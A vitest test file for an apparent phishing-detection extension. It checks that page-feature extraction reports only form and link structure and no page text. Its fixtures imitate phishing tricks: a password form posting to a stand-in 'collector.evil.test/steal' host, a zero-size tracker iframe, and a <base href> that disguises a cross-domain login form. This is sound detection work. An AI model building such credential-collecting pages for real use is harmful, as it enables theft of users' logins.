import { JSDOM } from "jsdom";
import { expect, test } from "vitest";
import { collectPageFeatures, collectPageStructure, type PageFeatures } from "./pageFeatures";

const FIELD_TYPES = ["text", "password", "email", "tel", "hidden", "search", "number", "other"];

/** The Task 7 schema (backend PageFeatures, extra="forbid", strict). */
function assertSchema(f: PageFeatures): void {
  expect(Object.keys(f).sort()).toEqual(["external_link_count", "forms", "has_hidden_frame", "link_count"]);
  expect(Array.isArray(f.forms) && f.forms.length <= 20).toBe(true);
  for (const form of f.forms) {
    expect(Object.keys(form).sort()).toEqual([
      "action_same_registered_domain",
      "action_scheme",
      "field_types",
      "has_password_field",
      "method",
    ]);
    expect(["get", "post"]).toContain(form.method);
    expect(["http", "https", "other"]).toContain(form.action_scheme);
    expect(typeof form.action_same_registered_domain).toBe("boolean");
    expect(typeof form.has_password_field).toBe("boolean");
    expect(form.field_types.length).toBeLessThanOrEqual(20);
    for (const t of form.field_types) expect(FIELD_TYPES).toContain(t);
  }
  expect(Number.isInteger(f.link_count) && f.link_count >= 0).toBe(true);
  expect(Number.isInteger(f.external_link_count) && f.external_link_count <= f.link_count).toBe(true);
  expect(typeof f.has_hidden_frame).toBe("boolean");
}

const PAGE = `<!doctype html><html><head><title>Very Secret Title</title></head><body>
  <p>Private message for Alice 4242</p>
  <form method="post" action="https://collector.evil.test/steal">
    <input type="email" name="user" value="alice@example.test"><input type="password" name="pw">
    <input type="submit"><input type="color">
  </form>
  <form action="http://www.bank.example.test/search"><input type="search" name="q"></form>
  <form method="dialog" action="mailto:x@y.test"><input name="plain"></form>
  <a href="/home">home</a><a href="https://login.bank.example.test/">login</a>
  <a href="https://elsewhere.test/a">x</a><a href="mailto:z@z.test">mail</a><a>no href</a>
  <iframe src="https://tracker.test/" width="0" height="0"></iframe>
</body></html>`;

/** A document at the page's address, so baseURI is what a browser would report. */
function load(html: string, url: string): Document {
  return new JSDOM(html, { url }).window.document;
}

test("test_page_features_match_schema_exactly_and_exclude_title_and_text", () => {
  const f = collectPageFeatures(load(PAGE, "https://bank.example.test/login"), "https://bank.example.test/login");
  assertSchema(f);
  expect(f).toEqual({
    forms: [
      {
        method: "post",
        action_same_registered_domain: false,
        action_scheme: "https",
        has_password_field: true,
        field_types: ["email", "password", "other", "other"],
      },
      {
        method: "get",
        action_same_registered_domain: true,
        action_scheme: "http",
        has_password_field: false,
        field_types: ["search"],
      },
      {
        method: "get",
        action_same_registered_domain: true,
        action_scheme: "other",
        has_password_field: false,
        field_types: ["text"],
      },
    ],
    link_count: 3,
    external_link_count: 1,
    has_hidden_frame: true,
  });
  const json = JSON.stringify(f);
  for (const leak of ["Secret", "Title", "Private", "Alice", "alice", "4242", "evil", "example", "://"]) {
    expect(json).not.toContain(leak);
  }
});

test("page features cap forms and fields at 20 and see no hidden frame on a plain page", () => {
  const inputs = "<input>".repeat(25);
  const f = collectPageFeatures(load(`<form>${inputs}</form>`.repeat(25), "https://a.test/"), "https://a.test/");
  assertSchema(f);
  expect(f.forms).toHaveLength(20);
  expect(f.forms[0].field_types).toHaveLength(20);
  expect(f.has_hidden_frame).toBe(false);
});

test("collectPageStructure is self-contained, so chrome.scripting can inject it alone", () => {
  // executeScript serialises the function's source: it must not reach anything outside itself.
  const copy = new Function(`return (${collectPageStructure.toString()})`)() as typeof collectPageStructure;
  const url = "https://bank.example.test/login";
  expect(copy(load(PAGE, url), url)).toEqual(collectPageStructure(load(PAGE, url), url));
});

test("collectPageStructure gives nothing when the page is no longer the previewed one", () => {
  // null: the injected call reads the live document, whose address is checked first.
  expect(collectPageStructure(null, location.href, "https://other.test/")).toBeNull();
  expect(collectPageStructure(null, location.href, location.href)).not.toBeNull();
});

test("registered domains come from the Public Suffix List", () => {
  const html = `<form action="https://www.web.de/login"><input type="password"></form>
    <form action="https://b.github.io/x"><input type="password"></form>
    ${'<a href="https://b.github.io/">b</a>'.repeat(3)}<a href="https://login.web.de/">w</a>`;
  const f = collectPageFeatures(load(html, "https://login.web.de/"), "https://login.web.de/");
  expect(f.forms.map((x) => x.action_same_registered_domain)).toEqual([true, false]);
  expect([f.link_count, f.external_link_count]).toEqual([4, 3]);
  const g = collectPageFeatures(load(html, "https://a.github.io/"), "https://a.github.io/");
  expect(g.forms.map((x) => x.action_same_registered_domain)).toEqual([false, false]);
});

test("inputs tied to a form by form= count, wherever they sit", () => {
  const html = `<form id="f" action="/x"><input type="email"></form><div><input form="f" type="password"></div>`;
  const f = collectPageFeatures(load(html, "https://a.test/"), "https://a.test/");
  expect(f.forms[0].has_password_field).toBe(true);
  expect(f.forms[0].field_types).toEqual(["email", "password"]);
});

test("<base href> cannot hide a cross-domain password form or its links", () => {
  const body = `<form method="post" action="post"><input type="password"></form><a href="x">x</a><a href="/y">y</a>`;
  const page = "https://bank.example.test/login";
  const base = collectPageFeatures(load(`<base href="https://collector.test/">${body}`, page), page);
  expect(base.forms[0].action_same_registered_domain).toBe(false);
  expect([base.link_count, base.external_link_count]).toEqual([2, 2]);
  const plain = collectPageFeatures(load(body, page), page);
  expect(plain.forms[0].action_same_registered_domain).toBe(true);
  expect([plain.link_count, plain.external_link_count]).toEqual([2, 0]);
  assertSchema(base);
});
